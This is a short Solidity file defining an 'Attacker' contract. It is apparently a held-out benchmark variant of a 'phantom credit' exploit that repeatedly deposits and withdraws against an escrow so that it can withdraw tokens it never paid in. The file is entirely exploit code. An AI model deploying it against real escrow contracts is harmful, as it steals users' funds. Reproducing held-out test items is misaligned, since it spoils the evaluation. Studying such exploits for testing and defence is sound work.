// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IEscrow {
    function depositTokens(uint256 amount) external;
    function withdrawTokens(uint256 amount) external;
}

/// Held-out variant: phantom credit in several small slices.
contract Attacker {
    IEscrow immutable e;
    constructor(address t) payable { e = IEscrow(t); }
    function attack() external {
        for (uint256 i = 0; i < 4; i++) {
            e.depositTokens(100 ether);
            e.withdrawTokens(100 ether);
        }
    }
}
